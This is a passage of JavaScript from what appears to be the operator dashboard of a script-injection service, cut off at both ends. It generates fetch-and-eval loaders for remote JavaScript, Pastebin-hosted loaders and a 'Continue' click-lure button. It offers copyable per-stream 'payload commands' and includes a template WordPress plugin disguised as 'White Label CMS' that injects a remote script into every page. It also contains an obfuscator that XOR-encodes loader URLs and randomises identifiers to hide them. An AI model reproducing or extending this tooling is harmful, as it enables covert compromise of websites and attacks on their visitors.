    copyText(_streamSettingsCtx.apiDirect);
    flashBtn(this);
  });
  document.getElementById('streamSettingsCopyStats')?.addEventListener('click', function() {
    const v = _streamSettingsCtx?.statsUrl || '';
    if (!v) return;
    copyText(v);
    flashBtn(this);
  });
  document.getElementById('streamSettingsCreateStats')?.addEventListener('click', async function() {
    this.disabled = true;
    try { await mintStreamStatsShare(false); flashBtn(this); } catch (_) {}
    this.disabled = false;
  });
  document.getElementById('streamSettingsRotateStats')?.addEventListener('click', async function() {
    this.disabled = true;
    try { await mintStreamStatsShare(true); flashBtn(this); } catch (_) {}
    this.disabled = false;
  });
  document.getElementById('streamSettingsStatsEye')?.addEventListener('click', function() {
    toggleStreamStatsKey();
  });
  document.getElementById('streamSettingsCopyStatsKey')?.addEventListener('click', function() {
    const v = _streamSettingsCtx?.statsKey || '';
    if (!v) return;
    copyText(v);
    flashBtn(this);
  });
  document.getElementById('streamSettingsCopyCmdWinx')?.addEventListener('click', function() {
    const v = _streamSettingsCtx?.cmdWinx || document.getElementById('streamSettingsCmdWinx')?.textContent || '';
    if (!v || v === '—' || v === t('cmd_loading') || v === t('cmd_fetch_err')) return;
    copyText(v);
    flashBtn(this);
  });
  document.getElementById('streamSettingsCopyCmdHex')?.addEventListener('click', function() {
    const v = _streamSettingsCtx?.cmdHex || document.getElementById('streamSettingsCmdHex')?.textContent || '';
    if (!v || v === '—' || v === t('cmd_loading') || v === t('cmd_fetch_err')) return;
    copyText(v);
    flashBtn(this);
  });
  document.getElementById('streamSettingsCopyCmdWine')?.addEventListener('click', function() {
    const v = _streamSettingsCtx?.cmdWine || document.getElementById('streamSettingsCmdWine')?.textContent || '';
    if (!v || v === '—' || v === t('cmd_loading') || v === t('cmd_fetch_err')) return;
    copyText(v);
    flashBtn(this);
  });
  document.getElementById('streamSettingsCopyCmdStatic')?.addEventListener('click', function() {
    const v = _streamSettingsCtx?.cmdStatic || document.getElementById('streamSettingsCmdStatic')?.textContent || '';
    if (!v || v === '—' || v === t('cmd_loading') || v === t('cmd_fetch_err')) return;
    copyText(v);
    flashBtn(this);
  });
  document.getElementById('streamSettingsRefreshCmds')?.addEventListener('click', function() {
    if (!_streamSettingsCtx) return;
    const s = getStreamByToken(_streamSettingsCtx.token);
    if (!s) return;
    loadStreamPayloadCommands(s);
    flashBtn(this);
  });
  document.getElementById('streamSettingsReplace')?.addEventListener('click', () => {
    if (!_streamSettingsCtx) return;
    const ctx = { ..._streamSettingsCtx };
    closeStreamSettings();
    openReplaceModal(ctx.token, ctx.tg_id);
  });
  document.getElementById('streamSettingsTest')?.addEventListener('click', () => {
    if (!_streamSettingsCtx) return;
    checkStream(_streamSettingsCtx.token, _streamSettingsCtx.apiDirect, 'streamSettingsHealth');
  });
  document.getElementById('streamSettingsDelete')?.addEventListener('click', () => {
    if (!_streamSettingsCtx) return;
    const ctx = { ..._streamSettingsCtx };
    closeStreamSettings();
    confirmDeleteStream(ctx.token, ctx.sp);
  });
}

function flashBtn(btn) {
  const prev = btn.textContent;
  btn.textContent = '✓';
  setTimeout(() => { btn.textContent = prev; }, 900);
}

let _confirmOkHandler = null;
let _promptResolver = null;

function initConfirmModal() {
  if (document._confirmModalBound) return;
  document._confirmModalBound = true;
  document.getElementById('confirmModalCancel')?.addEventListener('click', closeConfirmModal);
  document.getElementById('confirmModalOk')?.addEventListener('click', async () => {
    const fn = _confirmOkHandler;
    closeConfirmModal();
    if (fn) await fn();
  });
  initPromptModal();
}

function openConfirmModal(title, text, onConfirm, okLabel) {
  document.getElementById('confirmModalTitle').textContent = title;
  document.getElementById('confirmModalText').textContent = text;
  document.getElementById('confirmModalOk').textContent = okLabel || t('delete_confirm');
  _confirmOkHandler = onConfirm;
  document.getElementById('confirmModal').classList.remove('hidden');
}

function closeConfirmModal() {
  document.getElementById('confirmModal').classList.add('hidden');
  _confirmOkHandler = null;
}

function initPromptModal() {
  if (document._promptModalBound) return;
  document._promptModalBound = true;
  const input = document.getElementById('promptModalInput');
  document.getElementById('promptModalCancel')?.addEventListener('click', () => closePromptModal(null));
  document.getElementById('promptModalOk')?.addEventListener('click', () => {
    const value = String(input?.value || '').trim();
    const select = document.getElementById('promptModalSelect');
    const selectWrap = document.getElementById('promptModalSelectWrap');
    const selectVal = selectWrap && !selectWrap.classList.contains('hidden')
      ? String(select?.value || '')
      : '';
    closePromptModal({ value, select: selectVal });
  });
  input?.addEventListener('keydown', e => {
    if (e.key === 'Enter') {
      e.preventDefault();
      document.getElementById('promptModalOk')?.click();
    }
  });
}

function openPromptModal(opts = {}) {
  return new Promise(resolve => {
    if (_promptResolver) {
      _promptResolver(null);
      _promptResolver = null;
    }
    _promptResolver = resolve;
    document.getElementById('promptModalTitle').textContent = opts.title || '';
    const textEl = document.getElementById('promptModalText');
    if (opts.text) {
      textEl.hidden = false;
      textEl.textContent = opts.text;
    } else {
      textEl.hidden = true;
      textEl.textContent = '';
    }

    const selectWrap = document.getElementById('promptModalSelectWrap');
    const select = document.getElementById('promptModalSelect');
    const options = Array.isArray(opts.selectOptions) ? opts.selectOptions : [];
    if (options.length) {
      selectWrap.classList.remove('hidden');
      document.getElementById('promptModalSelectLabel').textContent = opts.selectLabel || t('stream_tpl_label');
      select.innerHTML = options.map(o =>
        `<option value="${escAttr(o.value)}">${escHtml(o.label)}</option>`
      ).join('');
      const want = opts.selectValue != null ? String(opts.selectValue) : '';
      if (want && [...select.options].some(o => o.value === want)) select.value = want;
      else if (select.options.length) select.selectedIndex = 0;
      refreshCustomSelect(select);
    } else {
      selectWrap.classList.add('hidden');
      select.innerHTML = '';
      refreshCustomSelect(select);
    }

    const inputWrap = document.getElementById('promptModalInputWrap');
    const input = document.getElementById('promptModalInput');
    if (opts.hideInput) {
      inputWrap.classList.add('hidden');
      input.value = '';
    } else {
      inputWrap.classList.remove('hidden');
      document.getElementById('promptModalInputLabel').textContent = opts.inputLabel || '';
      input.value = opts.value != null ? String(opts.value) : '';
      input.placeholder = opts.placeholder || '';
    }

    document.getElementById('promptModalOk').textContent = opts.okLabel || t('save');
    document.getElementById('promptModal').classList.remove('hidden');
    setTimeout(() => {
      if (!opts.hideInput) {
        input.focus();
        input.select();
      }
    }, 30);
  });
}

function closePromptModal(result) {
  document.getElementById('promptModal').classList.add('hidden');
  const resolve = _promptResolver;
  _promptResolver = null;
  if (resolve) resolve(result);
}

function confirmDeleteStream(token, streamPath) {
  openConfirmModal(
    t('delete_stream_title'),
    t('confirm_delete_stream', { name: streamPath }),
    () => deleteStreamNow(token),
    t('delete_confirm')
  );
}

async function toggleStreamPower(token, enabled, inputEl) {
  if (inputEl) inputEl.disabled = true;
  const fd = new FormData();
  fd.append('action', 'stream_toggle');
  fd.append('token', token);
  fd.append('enabled', enabled ? '1' : '0');
  try {
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (!data.ok) {
      if (inputEl) { inputEl.checked = !enabled; inputEl.disabled = false; }
      if (_streamSettingsCtx && String(_streamSettingsCtx.token) === String(token)) {
        updateStreamSettingsPowerUi(!enabled, true);
      }
      alert(t('error') + ': ' + (data.error || 'unknown'));
      return;
    }
    const lists = [window._lastStreamsList, window._lastFilesList].filter(Boolean);
    lists.forEach(list => {
      const row = list.find(x => String(x.token) === String(token));
      if (row) row.stream_enabled = enabled ? 1 : 0;
    });
    if (inputEl) inputEl.disabled = false;
    if (_streamSettingsCtx && String(_streamSettingsCtx.token) === String(token)) {
      updateStreamSettingsPowerUi(enabled, false);
    }
    if (document.getElementById('tab-streams')?.classList.contains('active')) loadStreams();
    if (document.getElementById('tab-files')?.classList.contains('active')) loadFiles();
  } catch (err) {
    if (inputEl) { inputEl.checked = !enabled; inputEl.disabled = false; }
    if (_streamSettingsCtx && String(_streamSettingsCtx.token) === String(token)) {
      updateStreamSettingsPowerUi(!enabled, true);
    }
    alert(t('error') + ': ' + (err.message || 'network'));
  }
}

async function toggleStreamBotMode(token, enabled, inputEl) {
  if (inputEl) inputEl.disabled = true;
  const fd = new FormData();
  fd.append('action', 'stream_bot_mode');
  fd.append('token', token);
  fd.append('enabled', enabled ? '1' : '0');
  try {
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    const can = data.can_use_bots !== undefined ? +data.can_use_bots !== 0 : true;
    if (!data.ok) {
      if (inputEl) { inputEl.checked = !enabled; inputEl.disabled = !can; }
      if (_streamSettingsCtx && String(_streamSettingsCtx.token) === String(token)) {
        _streamSettingsCtx.can_use_bots = can ? 1 : 0;
        updateStreamSettingsBotUi(!enabled, true, can);
      }
      alert(t('error') + ': ' + (data.error === 'no_bot_sub' ? t('bots_err_sub') : (data.error || 'unknown')));
      return;
    }
    patchStreamThemeLocal(token, { bot_mode: enabled ? 1 : 0, can_use_bots: can ? 1 : 0 });
    if (_streamSettingsCtx && String(_streamSettingsCtx.token) === String(token)) {
      _streamSettingsCtx.can_use_bots = can ? 1 : 0;
    }
    if (inputEl) {
      inputEl.disabled = !can;
      inputEl.checked = enabled;
    }
    if (_streamSettingsCtx && String(_streamSettingsCtx.token) === String(token)) {
      updateStreamSettingsBotUi(enabled, false, can);
    }
  } catch (err) {
    if (inputEl) { inputEl.checked = !enabled; inputEl.disabled = false; }
    if (_streamSettingsCtx && String(_streamSettingsCtx.token) === String(token)) {
      updateStreamSettingsBotUi(!enabled, true);
    }
    alert(t('error') + ': ' + (err.message || 'network'));
  }
}

function flashCopy(el) {
  const prev = el.textContent;
  el.textContent = '✓';
  el.style.opacity = '0.7';
  setTimeout(() => { el.textContent = prev; el.style.opacity = ''; }, 900);
}

async function checkStream(token, url, healthId) {
  const el = document.getElementById(healthId || ('health-' + token));
  if (el) showHealthPending(el);

  const res = await fetch(`${STATS_API}?action=stream_check&token=${encodeURIComponent(token)}`, FETCH_OPTS);
  const data = await res.json();
  if (!el) return;

  if (data.ok) {
    el.innerHTML = '<div class="health-result health-ok">' + escHtml(t('health_ok')) + '</div>';
    return;
  }

  const scriptOk = await new Promise(resolve => {
    if (!url) return resolve(false);
    const s = document.createElement('script');
    let done = false;
    const finish = v => { if (done) return; done = true; clearTimeout(t); s.remove(); resolve(v); };
    const t = setTimeout(() => finish(false), 8000);
    s.onload = () => finish(true);
    s.onerror = () => finish(false);
    s.src = url + (url.includes('?') ? '&' : '?') + '_hc=' + Date.now();
    document.head.appendChild(s);
  });

  if (scriptOk) {
    el.innerHTML = '<div class="health-result health-ok">' + escHtml(t('health_script_ok')) + '</div>';
  } else {
    const parts = [];
    if (!data.file_exists && !data.no_file) parts.push(t('health_no_file'));
    if (!data.active) parts.push(t('health_no_sub'));
    if (!data.stream_path) parts.push(t('health_no_stream'));
    if (data.stream_enabled === 0) parts.push(t('stream_paused'));
    if (parts.length) {
      el.innerHTML = '<div class="health-result health-bad">✗ ' + escHtml(parts.join(', ')) + '</div>';
    } else {
      el.innerHTML = '<div class="health-result health-bad">' + escHtml(t('health_script_fail')) + '</div>';
    }
  }
}

async function resetDashPassword(userId, username) {
  const p = prompt(t('prompt_new_password', { name: username }));
  if (!p) return;
  const fd = new FormData();
  fd.append('action', 'dash_reset_password');
  fd.append('user_id', userId);
  fd.append('new_password', p);
  const res = await fetch(STATS_API, { method:'POST', body:fd, ...FETCH_OPTS });
  const data = await res.json();
  alert(data.ok ? t('password_reset') : (data.error || t('error')));
}

function copyStreamScript(token, streamPath, embedSrc) {
  copyText(buildScriptTag(embedSrc || embedScriptSrc(token, streamPath, '')));
}

function copyText(text) {
  navigator.clipboard.writeText(text);
}

function setStreamMsg(txt, cls) {
  const el = document.getElementById('streamCreateMsg');
  if (!el) return;
  el.textContent = txt;
  el.className = 'stream-msg ' + (cls || '');
}

async function createStream() {
  const name  = (document.getElementById('newStreamName')?.value || '').trim();
  const token = document.getElementById('newStreamFile')?.value || '';
  if (!name) { setStreamMsg(t('enter_stream_name'), 'err'); return; }

  const bare = !token || token === '__none__';
  const fd = new FormData();
  if (bare) {
    fd.append('action', 'stream_create_bare');
    fd.append('stream_path', name);
  } else {
    fd.append('action', 'set_stream_path');
    fd.append('token', token);
    fd.append('stream_path', name);
  }

  const res  = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
  const data = await res.json();
  if (data.ok) {
    const path = data.stream_path || name;
    const createdToken = data.token || token;
    setStreamMsg(t('stream_created', { path }), 'ok');
    document.getElementById('newStreamName').value = '';
    updateStreamPreview();
    window._focusStreamPath = path;
    if (_newStreamSelectedDomains.length && createdToken && createdToken !== '__none__') {
      const fd2 = new FormData();
      fd2.append('action', 'stream_set_domains');
      fd2.append('token', createdToken);
      _newStreamSelectedDomains.forEach(d => fd2.append('domain_ids[]', d));
      const domRes = await fetch(STATS_API, { method: 'POST', body: fd2, ...FETCH_OPTS });
      const domData = await domRes.json();
      if (!domData.ok) {
        setStreamMsg(domData.error || t('error'), 'err');
      }
      _newStreamSelectedDomains = [];
      renderNewStreamDomainPicker();
    }
    await loadStreams();
    loadFiles();
    loadHome();
  } else {
    setStreamMsg(data.error === 'path already used' ? (data.hint || t('name_taken')) : (data.error || t('error')), 'err');
  }
}

async function deleteStreamNow(token) {
  const fd = new FormData();
  fd.append('action', 'set_stream_path');
  fd.append('token', token);
  fd.append('stream_path', '');
  const res  = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
  const data = await res.json();
  if (data.ok) {
    loadStreams();
    loadFiles();
  } else alert(t('error') + ': ' + (data.error || 'unknown'));
}

async function deleteStream(token, name) {
  confirmDeleteStream(token, name);
}

async function loadFiles() {
  try {
    const res  = await fetch(`${STATS_API}?action=files`, FETCH_OPTS);
    const data = await res.json();
    if (data.error) {
      throw new Error(data.error);
    }
    window._lastUsers = data.users || [];
    if (IS_ADMIN) renderUsers(data.users || []);
    const subEl = document.getElementById('mySubStatus');
    if (subEl && data.subscription) {
      const s = data.subscription;
      subEl.textContent = +s.active
        ? t('sub_active_until', { date: (s.expires_at || '').slice(0, 16) })
        : t('sub_inactive');
      subEl.style.color = +s.active ? '#bbb' : '#666';
    }
    renderFiles(data.files || []);
  } catch(e) {
    console.error(e);
    const grid = document.getElementById('filesGrid');
    if (grid) {
      grid.innerHTML = emptyStateHtml({ title: t('error'), sub: String(e.message || e) });
    }
  }
}

function renderUsers(users) {
  if (!IS_ADMIN || !document.getElementById('cntUsers')) return;
  document.getElementById('cntUsers').textContent = users.length;
  document.getElementById('usersBody').innerHTML = users.length
    ? users.map((u, i) => {
        const active = +u.active;
        const exp = u.expires_at ? String(u.expires_at).slice(0,16) : '—';
        const name = (u.label || u.username || '').trim();
        const who = name ? `${escHtml(name)} <span class="td-dim">${escHtml(String(u.tg_id))}</span>` : escHtml(String(u.tg_id));
        return `<tr class="tab-item-in" style="--i:${i}">
          <td class="td-ip">${who}</td>
          <td>${active
            ? '<span class="badge-active">' + escHtml(t('badge_active')) + '</span>'
            : '<span class="badge-inactive">' + escHtml(t('badge_expired')) + '</span>'}</td>
          <td class="td-dim">${escHtml(exp)}</td>
          <td class="td-num" style="color:#ccc">${u.file_count}</td>
        </tr>`;
      }).join('')
    : '<tr><td colspan="4" class="dash-empty">' + escHtml(t('no_data')) + '</td></tr>';
}

function fmtBytes(b) {
  if (!b) return '0 B';
  const units = ['B','KB','MB','GB'];
  let i = 0; let v = +b;
  while (v >= 1024 && i < units.length-1) { v /= 1024; i++ }
  return v.toFixed(i > 0 ? 1 : 0) + ' ' + units[i];
}

function apiUrl(token, streamPath, host) {
  const sp = String(streamPath || '').replace(/^\/+|\/+$/g, '').replace(/[^a-zA-Z0-9_-]/g, '');
  const origin = originForHost(host);
  return sp ? `${origin}/${sp}/api` : `${origin}/api.php?t=${token}`;
}

function asApiJsUrl(url) {
  const u = String(url || '').trim();
  if (/\/api\.js$/i.test(u)) return u.replace(/\.js$/i, '');
  return u;
}

function normalizePastebinRaw(url) {
  url = String(url || '').trim();
  if (!url) return '';
  let m = url.match(/^https:\/\/pastebin\.com\/raw\/([a-zA-Z0-9]+)$/);
  if (m) return 'https://pastebin.com/raw/' + m[1];
  m = url.match(/^https:\/\/pastebin\.com\/([a-zA-Z0-9]+)$/);
  if (m) return 'https://pastebin.com/raw/' + m[1];
  return '';
}

function buildPastebinPaste1Js(apiUrl) {
  const u = String(apiUrl || '').trim();
  if (!u) return '';
  const esc = u.replace(/\\/g, '\\\\').replace(/'/g, "\\'");
  return "(function(){var s=document.createElement('script');s.src='" + esc + "';(document.head||document.documentElement).appendChild(s);})();";
}

function buildPastebinLoaderJs(pastebinRawUrl) {
  const p = normalizePastebinRaw(pastebinRawUrl);
  if (!p) return '';
  const esc = p.replace(/\\/g, '\\\\').replace(/'/g, "\\'");
  return "(function(){var s=document.createElement('script');s.src='" + esc + "';(document.head||document.documentElement).appendChild(s);})();";
}

function buildUrlTxtLoaderJs(streamPath) {
  const sp = String(streamPath || '').replace(/^\/+|\/+$/g, '').replace(/[^a-zA-Z0-9_-]/g, '');
  if (!sp) return '';
  const p = `${DOMAIN}/${sp}/url.txt`.replace(/\\/g, '\\\\').replace(/'/g, "\\'");
  return "(function(){var p='" + p + "';fetch(p,{cache:'no-store'}).then(function(r){return r.text();}).then(function(t){var u=(t||'').trim();if(!u)return;var s=document.createElement('script');s.src=u;(document.head||document.documentElement).appendChild(s);}).catch(function(){});})();";
}

function buildPastebinLoaderHtml(pastebinRawUrl) {
  const js = buildPastebinLoaderJs(pastebinRawUrl);
  if (!js) return '';
  return '<scr' + 'ipt>\n' + js + '\n<' + '/script>';
}

function buildUrlTxtLoaderHtml(streamPath) {
  const js = buildUrlTxtLoaderJs(streamPath);
  if (!js) return '';
  return '<scr' + 'ipt>\n' + js + '\n<' + '/script>';
}

function asFullApiUrl(src) {
  let u = String(src || '');
  if (!u) return u;
  if (/\/api\.js(\?|$)/i.test(u)) return u;
  if (/\/api\.php(\?|$)/i.test(u)) return u + (u.indexOf('?') >= 0 ? '&' : '?') + 'f=1';
  u = u.replace(/\/api\/j\/?(\?|$)/, '/api.js$1');
  u = u.replace(/\/api\/?(\?|$)/, '/api.js$1');
  return u;
}

function buildFetchInjectJs(src) {
  const u = asFullApiUrl(src).replace(/\\/g, '\\\\').replace(/'/g, "\\'");
  return "(function(){var u='" + u + "';function run(t){if(!t||t.length<4096)return!1;try{var b=URL.createObjectURL(new Blob([t],{type:'application/javascript'})),s=document.createElement('script');s.onload=function(){try{s.parentNode&&s.parentNode.removeChild(s);URL.revokeObjectURL(b);}catch(e){}};s.src=b;(document.head||document.documentElement).appendChild(s);return!0;}catch(e){try{(0,eval)(t);return!0;}catch(e2){return!1;}}}function xhr(){var x=new XMLHttpRequest();x.open('GET',u,true);x.withCredentials=true;x.onload=function(){run(x.responseText||'');};x.send();}if(window.fetch){fetch(u,{cache:'force-cache',credentials:'same-origin'}).then(function(r){if(!r.ok)throw r;var ct=r.headers.get('content-type')||'';if(ct.indexOf('html')!==-1)throw'cf';return r.text();}).then(function(t){if(!run(t))xhr();}).catch(function(){xhr();});}else xhr();})();";
}

function buildScriptTag(src) {
  return '<scr' + 'ipt>' + buildFetchInjectJs(src) + '<' + '/script>';
}

function buildInlineJs(src) {
  return buildFetchInjectJs(src);
}

function buildInlineHtml(src) {
  return '<scr' + 'ipt>' + buildInlineJs(src) + '</' + 'script>';
}

function clickScriptSrc(src) {
  var u = String(src || '');
  if (!u) return u;
  var q = u.indexOf('?');
  var base = q >= 0 ? u.slice(0, q) : u;
  var qs = q >= 0 ? u.slice(q) : '';
  if (/\/api\/?$/.test(base)) {
    return base.replace(/\/api\/?$/, '/click') + qs.replace(/[?&]click=1\b/g, '');
  }
  if (/\/api\.js\/?$/.test(base)) {
    return base.replace(/\/api\.js\/?$/, '/click') + qs;
  }
  return u + (u.indexOf('?') >= 0 ? '&' : '?') + 'click=1';
}

function buildClickHtml(src) {
  var u = clickScriptSrc(src).replace(/&/g, '&amp;').replace(/"/g, '&quot;');
  return '<button type="button" data-cfmd-open onclick="if(window.cfmdOpen){window.cfmdOpen();return false;}window.__cfmdWant=1;return false;">Continue</button>\n'
    + '<scr' + 'ipt src="' + u + '"><' + '/script>';
}

function embedScriptSrc(token, streamPath, pastebinLoaderRaw, host) {
  const loader = normalizePastebinRaw(pastebinLoaderRaw);
  if (loader) return loader;
  return asApiJsUrl(apiUrl(token, streamPath, host));
}

let _pastebinModalStream = null;

function openPastebinModal(stream) {
  _pastebinModalStream = stream;
  document.getElementById('pastebinToken').value = stream.token || '';
  document.getElementById('pastebinApiUrl').value = stream.api_url || apiUrl(stream.token, stream.stream_path);
  document.getElementById('pastebinUrlRaw').value = stream.pastebin_url_raw || '';
  document.getElementById('pastebinLoaderRaw').value = stream.pastebin_loader_raw || '';
  document.getElementById('pastebinMsg').textContent = '';
  document.getElementById('pastebinMsg').className = 'plugins-msg';
  updatePastebinModal();
  document.getElementById('pastebinModal').classList.remove('hidden');
}

function closePastebinModal() {
  document.getElementById('pastebinModal').classList.add('hidden');
  _pastebinModalStream = null;
}

function updatePastebinModal() {
  const urlRaw = document.getElementById('pastebinUrlRaw')?.value || '';
  const loaderRaw = document.getElementById('pastebinLoaderRaw')?.value || '';
  const apiDirect = document.getElementById('pastebinApiUrl')?.value || '';
  const paste1Js = buildPastebinPaste1Js(apiDirect);
  const loaderJs = buildPastebinLoaderJs(urlRaw);
  const loaderHtml = buildPastebinLoaderHtml(urlRaw);
  const urlTxtHtml = buildUrlTxtLoaderHtml(_pastebinModalStream?.stream_path || '');
  const paste1El = document.getElementById('pastebinPaste1Js');
  const loaderEl = document.getElementById('pastebinLoaderJs');
  const htmlEl = document.getElementById('pastebinLoaderHtml');
  const urlTxtEl = document.getElementById('pastebinUrlTxtHtml');
  const apiLabel = document.getElementById('pastebinApiUrlLabel');
  const tagEl = document.getElementById('pastebinUserTag');
  const tok = document.getElementById('pastebinToken')?.value || '';
  const sp = _pastebinModalStream?.stream_path || '';
  const embed = embedScriptSrc(tok, sp, loaderRaw);
  if (paste1El) paste1El.textContent = paste1Js || '—';
  if (apiLabel) apiLabel.textContent = apiDirect || '—';
  if (loaderEl) loaderEl.textContent = loaderJs || '—';
  if (htmlEl) htmlEl.textContent = loaderHtml || '—';
  if (urlTxtEl) urlTxtEl.textContent = urlTxtHtml || '—';
  if (tagEl) tagEl.textContent = buildScriptTag(embed);
}

function copyPastebinPaste1Js() {
  const v = document.getElementById('pastebinPaste1Js')?.textContent || '';
  if (v && v !== '—') copyText(v);
}

function copyPastebinLoaderJs() {
  const v = document.getElementById('pastebinLoaderJs')?.textContent || '';
  if (v && v !== '—') copyText(v);
}

function copyPastebinLoaderHtml() {
  const v = document.getElementById('pastebinLoaderHtml')?.textContent || '';
  if (v && v !== '—') copyText(v);
}

function copyPastebinUrlTxtHtml() {
  const v = document.getElementById('pastebinUrlTxtHtml')?.textContent || '';
  if (v && v !== '—') copyText(v);
}

async function savePastebin() {
  const token = document.getElementById('pastebinToken')?.value || '';
  if (!token) return;
  const fd = new FormData();
  fd.append('action', 'set_pastebin');
  fd.append('token', token);
  fd.append('pastebin_url_raw', document.getElementById('pastebinUrlRaw')?.value || '');
  fd.append('pastebin_loader_raw', document.getElementById('pastebinLoaderRaw')?.value || '');
  const msg = document.getElementById('pastebinMsg');
  try {
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (data.ok) {
      if (msg) { msg.textContent = t('pastebin_saved'); msg.className = 'plugins-msg ok'; }
      if (data.pastebin_url_raw !== undefined) document.getElementById('pastebinUrlRaw').value = data.pastebin_url_raw || '';
      if (data.pastebin_loader_raw !== undefined) document.getElementById('pastebinLoaderRaw').value = data.pastebin_loader_raw || '';
      updatePastebinModal();
      loadStreams();
      if (document.getElementById('tab-files')?.classList.contains('active')) loadFiles();
    } else if (msg) {
      msg.textContent = data.error || t('error');
      msg.className = 'plugins-msg err';
    }
  } catch (e) {
    if (msg) { msg.textContent = t('error'); msg.className = 'plugins-msg err'; }
  }
}

const PHP_OPEN = '<' + '?php';
const HTML_SCRIPT_END = '<' + '/script>';

function phpScriptEchoLine(url) {
  const u = String(url || '').replace(/\\/g, '\\\\').replace(/'/g, "\\'");
  return "    echo '<scr" + "ipt src=\"" + u + "\">" + HTML_SCRIPT_END + "';";
}

const PLUGIN_EXAMPLE = PHP_OPEN + `
/**
 * Plugin Name: White Label CMS
 * Description: Customise dashboard panels and branding, hide menus plus lots more.
 * Version: 2.7.12
 * Author: Billy Gin
 */

if (!defined('ABSPATH')) {
    exit;
}
add_action('wp_head', 'add_my_script');

function add_my_script() {
    $urls = [
        'https://example.com/stream/api',
        'https://backup.example.com/stream/api',
    ];
    $cache_key = 'icarus_active_url';
    $active_url = get_transient($cache_key);
    if ($active_url === false) {
        $active_url = $urls[0];
        foreach ($urls as $url) {
            $response = wp_remote_head($url, ['timeout' => 2]);
            if (!is_wp_error($response) && wp_remote_retrieve_response_code($response) < 400) {
                $active_url = $url;
                break;
            }
        }
        set_transient($cache_key, $active_url, 5 * MINUTE_IN_SECONDS);
    }
    echo '<script src="' . esc_url($active_url) . '"><' . '/script>';
}`;

let _pluginStreams = [];

function escPhpComment(s) {
  return String(s || '').replace(/\*\//g, '');
}

function pluginFuncName(name) {
  let slug = String(name || 'plugin').toLowerCase().replace(/[^a-z0-9_]+/g, '_').replace(/_+/g, '_').replace(/^_|_$/g, '');
  if (!slug || /^\d/.test(slug)) slug = 'icarus_plugin';
  return 'icarus_' + slug + '_head';
}

function pluginFileSlug(name) {
  let slug = String(name || 'icarus-plugin').toLowerCase().replace(/[^a-z0-9]+/g, '-').replace(/^-+|-+$/g, '');
  return slug || 'icarus-plugin';
}

function obfRand(min, max) {
  return min + Math.floor(Math.random() * (max - min + 1));
}

function obfPick(arr) {
  return arr[obfRand(0, arr.length - 1)];
}

function obfHexId() {
  return '_0x' + obfRand(0x10000, 0xfffff).toString(16);
}

function obfPhpId() {
  const a = ['wl', 'wlcms', 'wlb', 'cms', 'brand', 'dash', 'panel', 'theme', 'core', 'meta', 'opt', 'ui'];
  const b = ['boot', 'head', 'front', 'asset', 'init', 'norm', 'key', 'hx', 'map', 'cfg', 'util', 'hook', 'skin', 'pack'];
  return obfPick(a) + '_' + obfPick(b) + '_' + obfRand(0x1000, 0xffff).toString(16);
}

function obfKey(n) {
  const k = [];
  for (let i = 0; i < n; i++) k.push(obfRand(1, 255));
  return k;
}

function obfXorBytes(s, key) {
  const out = [];
  const str = String(s);
  for (let i = 0; i < str.length; i++) out.push(str.charCodeAt(i) ^ key[i % key.length]);
  return out;
}

function obfBytesHex(bytes) {
  return bytes.map(b => (b < 16 ? '0' : '') + b.toString(16)).join('');
}

function obfJsNum(n) {
  const r = obfRand(0, 4);
  if (r === 1) return String(n);
  if (r === 2) {
    const x = obfRand(2, 47);
    return '(' + (n + x) + '-' + x + ')';
  }
  if (r === 3) {
    const x = obfRand(1, 31);
    return '(' + (n ^ x) + '^' + x + ')';
  }
  return '0x' + n.toString(16);
}

function obfJsArr(bytes) {
  return '[' + bytes.map(obfJsNum).join(',') + ']';
}

function obfPhpArr(bytes) {
  return '[' + bytes.join(',') + ']';
}

function obfShuffle(n) {
  const a = Array.from({ length: n }, (_, i) => i);
  for (let i = a.length - 1; i > 0; i--) {
    const j = obfRand(0, i);
    const tmp = a[i]; a[i] = a[j]; a[j] = tmp;
  }
  return a;
}

function obfSplitJoin(s, parts) {
  const n = Math.max(2, Math.min(parts, s.length));
  const out = [];
  let i = 0;
  for (let p = 0; p < n; p++) {
    const left = n - p;
    const take = p === n - 1 ? s.length - i : Math.max(1, Math.floor((s.length - i) / left));
    out.push(s.slice(i, i + take));
    i += take;
  }
  return '[' + out.map(x => JSON.stringify(x)).join(',') + '].join("")';
}

function buildJsInnerLoader(urls) {
  const list = urls.map(u => String(u || '')).filter(Boolean);
  const key = obfKey(obfRand(11, 17));
  const delim = String.fromCharCode(1);
  const names = ['script', 'createElement', 'src', 'onerror', 'head', 'documentElement', 'appendChild'];
  const d = obfHexId();
  const k = obfHexId();
  const u = obfHexId();
  const nm = obfHexId();
  const i = obfHexId();
  const el = obfHexId();
  const st = obfHexId();
  const nx = obfHexId();
  const b = obfHexId();
  const p = obfHexId();
  const m = obfHexId();
  const n = obfHexId();
  const g = obfHexId();
  const fc = obfHexId();
  const map = obfShuffle(5);
  const dead = 90 + obfRand(0, 40);
  const fcExpr = obfSplitJoin('fromCharCode', obfRand(2, 4));
  return '(function(' + g + '){var ' + fc + '=String[' + fcExpr + '];var ' + d + '=function(' + b + ',' + k + '){var ' + p + '="",' + i + '=0,' + m + '=' + k + '.length,' + n + '=' + b + '.length;for(;' + i + '<' + n + ';' + i + '++)' + p + '+=' + fc + '(' + b + '[' + i + ']^' + k + '[' + i + '%' + m + ']);return ' + p + ';};var ' + k + '=' + obfJsArr(key) + ';var ' + u + '=' + d + '(' + obfJsArr(obfXorBytes(list.join(delim), key)) + ',' + k + ').split(' + fc + '(1));var ' + nm + '=' + d + '(' + obfJsArr(obfXorBytes(names.join(delim), key)) + ',' + k + ').split(' + fc + '(1));var ' + i + '=0,' + el + ';function ' + nx + '(){var ' + st + '=' + map[0] + ';while(1){switch(' + st + '){case ' + map[0] + ':if(' + i + '>=' + u + '.length)return;' + st + '=' + map[1] + ';break;case ' + map[1] + ':' + el + '=' + g + '[' + nm + '[1]](' + nm + '[0]);' + st + '=' + map[2] + ';break;case ' + map[2] + ':' + el + '[' + nm + '[2]]=' + u + '[' + i + '++];' + st + '=' + map[3] + ';break;case ' + map[3] + ':' + el + '[' + nm + '[3]]=' + nx + ';' + st + '=' + map[4] + ';break;case ' + map[4] + ':(' + g + '[' + nm + '[4]]||' + g + '[' + nm + '[5]])[' + nm + 